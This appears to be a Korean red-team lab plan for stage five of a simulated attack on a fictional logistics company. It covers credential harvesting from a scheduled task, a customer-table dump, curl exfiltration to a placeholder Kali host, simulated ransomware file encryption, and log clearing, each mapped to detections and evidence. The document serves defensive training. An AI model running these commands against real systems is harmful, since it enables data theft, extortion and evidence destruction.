# 5단계 — 고객정보 유출 · 랜섬웨어 모사 · 안티포렌식 (③)

> **담당:** R-ATK · **코드:** [`skylogis-killchain/stage5-exfil-skylock/`](https://github.com/skylogis-project/skylogis-killchain/tree/main/stage5-exfil-skylock) (`01-exfil-receiver.py`, `02-exfil-commands.sh`, `skylock.cs`, `05-restore-extensions.ps1`) · **근거:** `project-plan.md` §3 · **상태:** 설계 확정, A5-06/07 생략 결정, 2026-12-10 실행(WBS 3.5 ✅, [`killchain-overview.md` §5.1](killchain-overview.md#51-2026-12-10-실행-기록-룰-off)) (기준일 2026-12-20)
> **ATT&CK:** T1005, T1213, T1560.001, T1048, T1041, T1486(모사), T1070.001, T1070.006

## 1. 목표와 성공 조건

| # | 목표 | 성공 조건 |
| --- | --- | --- |
| 5-① | 고객 개인정보 덤프 | `shipment_recipients` 5,000행 덤프 |
| 5-② | 외부 유출 | 덤프 파일을 `SKY-DC01`에서 `curl`로 Kali 수신 서버에 HTTP 전송 (D-40) |
| 5-③ | 랜섬웨어 모사 | C# SKYLOCK exe(`skylock.cs`)로 XOR 가역 암호화(키 `0x5B`, D-56) + `.SKYLOCK` 확장자 + 랜섬노트. 대상: `SKY-PC01` 로컬 결산 폴더 + `\\SKY-FS01\Finance` |
| 5-④ | ~~안티포렌식~~ | **생략** — 포렌식 증거 최대 보존을 위해 이벤트 로그 삭제(A5-06)·타임스톰핑(A5-07) 미실행 |

## 2. 전제 조건

| 항목 | 상태 |
| --- | --- |
| Domain Admin 권한 (3단계) | 3단계 결과 |
| DC `svc_backup` 예약작업에 `backup_admin` 평문 credential (D-39) | DA 권한으로 `schtasks /query /tn "SkyLogis_DB_Backup" /xml` → 평문 발견 → `SKY-DB01:3306` 직접 덤프 |
| `curl` HTTP 전송, 출발 `SKY-DC01` → Kali 수신 서버 (D-40) | `SKY-FW01` 서버망→WAN 아웃바운드 허용 "설정 미흡" 기준선 |
| 랜섬웨어 모사 대상 더미 파일 (`SKY-PC01` `Documents\결산\`, `\\SKY-FS01\Finance` D-54) | 구축 시 준비 |
| 각 자산 VM 스냅샷 (복구용) | 공격 직전 |

## 3. 수행 절차

```mermaid
sequenceDiagram
  autonumber
  participant A as 공격자 (SKY-DC01 DA 세션)
  participant H as SKY-DC01 (svc_backup 예약작업 D-39)
  participant DB as SKY-DB01
  participant FW as SKY-FW01
  participant K as Kali 수신 서버
  participant PC as SKY-PC01
  A->>H: DB 접속 계정 확보
  H->>DB: SELECT 전체 FROM shipment_recipients
  DB-->>H: 5,000행
  H->>H: zip 압축
  H->>FW: curl HTTP 전송 (D-40)
  FW->>K: 유출 완료
  A->>PC: .SKYLOCK 확장자 일괄 변경 + 랜섬노트
  A->>PC: wevtutil cl Security · Sysmon
  A->>PC: MFT 타임스톰핑
  Note over PC: Wazuh에는 삭제 전 이벤트 사본이 남는다
```

| 행위 ID | 행위 | 경로 | 비고 |
| --- | --- | --- | --- |
| A5-01 | DA 권한으로 `schtasks /query /tn "SkyLogis_DB_Backup" /xml` → `backup_admin` 평문 credential 확보 (D-39) | `SKY-DC01` | Sysmon 1 `schtasks.exe`, Security 4688 |
| A5-02 | `SELECT * FROM shipment_recipients;` (또는 `mysqldump skylogis_db shipment_recipients`) | `SKY-DC01`에서 `backup_admin`으로 `SKY-DB01:3306` 접속 (D-39) | `general.log` 대량 SELECT, 출발 IP `10.20.30.10` |
| A5-03 | 덤프 압축 (`zip`/`tar`) | 출발 호스트 | T1560.001 |
| A5-04 | `curl -X POST -F "file=@dump.zip" http://<Kali_IP>:<PORT>/upload` (D-40) | `SKY-DC01`(`10.20.30.10`) → `SKY-FW01` WAN → Kali | Suricata `DC` 대용량 HTTP 세션, filterlog 외부 전송, Sysmon 1 `curl.exe` |
| A5-05 | C# SKYLOCK exe 실행: XOR `0x5B` 암호화 + `.SKYLOCK` 확장자 + `README_SKYLOCK.txt` 드롭. PtH cmd에서 `skylock.cs`를 C2→타겟 전송 후 `csc.exe` 컴파일·실행 | `SKY-PC01` 로컬 + `\\10.20.30.40\Finance` | Sysmon 1 (`csc.exe`, `skylock.exe`), Sysmon 11 대량, FIM |
| A5-06 | ~~`wevtutil cl`~~ | **생략** — 포렌식 증거 보존 | — |
| A5-07 | ~~타임스톰핑~~ | **생략** — 포렌식 증거 보존 | — |
| A5-08 | (선택) 웹 EC2 로그 삭제 시도 `rm /var/log/skylogis/app.log` | 웹 EC2 | auditd `skylogis_log_tamper` |

## 4. 남는 증거

| 위치 | 로그 / 아티팩트 | 확인 포인트 |
| --- | --- | --- |
| `SKY-DB01` | `general.log` | 접속 계정·출발 IP, `shipment_recipients` 전체 SELECT, 반환 시각 |
| 출발 호스트 | 쉘 기록·auditd·Sysmon | 덤프·압축·전송 명령 |
| `SKY-FW01` | Suricata `DC`/`WORK` EVE, `filterlog` | 내부 → Kali 대용량 세션, DNS 터널이면 비정상 길이 서브도메인 질의 |
| `SKY-PC01` | Sysmon 11 | `TargetFilename=*.SKYLOCK` 짧은 시간 대량 |
| `SKY-PC01`·`SKY-DC01` | Security **1102**, System **104** | 로그 삭제 계정·시각 (삭제 직전까지의 이벤트는 Wazuh에 존재) |
| `SKY-PC01` 디스크 | `$MFT` (MFTECmd) | `SI Created` < `FN Created`, 0 소수점 시각 등 타임스톰핑 지표 |
| 웹 EC2 | auditd `skylogis_log_tamper` | 로그 파일 쓰기·삭제 |
| Wazuh | `archives.json` | 원본 삭제 후에도 남은 중앙 사본 → 안티포렌식 실패 입증 |

## 5. 기대 결과와 검증 연계

| 시험 ID | 행위 | 룰 OFF 기대 | 룰 ON 기대 |
| --- | --- | --- | --- |
| V5-01 | `shipment_recipients` 대량 SELECT | 5,000행 반환 | 계정 분리·접근 출발지 제한으로 거부 또는 `100901` 대량 조회 경보 |
| V5-02 | 외부 전송 | 전송 성공 | Suricata 대용량·DNS 터널 경보/차단 + `filterlog` 차단 |
| V5-03 | `.SKYLOCK` 대량 변경 | 변경 완료 | Wazuh 빈도 룰 경보 `100501` (변경 N건/60초) |
| V5-04 | `wevtutil cl` | 로그 삭제 | 1102 경보 `100502` (+ 중앙 사본 보존 확인) |
| V5-05 | 타임스톰핑 | 시각 변경 | 디스크 분석 탐지 (실시간 탐지는 범위 외로 명시) |

## 6. 개인정보 유출 규모 산정 입력값

| 항목 | 값 | 출처 |
| --- | --- | --- |
| 유출 레코드 수 | `general.log`·덤프 파일 행 수 (기대 5,000) | DB 로그 |
| 정보주체 수 | 수취인 고유 이름·전화 기준 (합성 데이터상 5,000) | 덤프 분석 |
| 항목 | 이름, 전화번호, 우편번호, 주소, 배송 요청사항 | 스키마 |
| 외부 전송 확인 여부 | 네트워크 세션·수신 서버 파일 | Suricata·Kali |

→ `06-compliance/pipa-ismsp-gap-diagnosis.md` §2의 신고·통지 판단에 사용한다.

## 7. 안전 수칙

- 유출 수신 서버는 랩 내 Kali로 한정하고, 수신 파일은 분석 후 삭제한다. 클라우드 스토리지·외부 서버로 보내지 않는다.
- 랜섬웨어 모사는 확장자 변경만 하며, 대상 폴더를 스크립트에 하드코딩해 범위를 벗어나지 않게 한다. 원복 스크립트(확장자 되돌리기)를 함께 준비한다.
- `wevtutil cl`은 공격 직전 EVTX를 별도 내보내 원본을 보존한 뒤 수행한다(분석 대조용, 분석팀 열람은 분석 완료 후).
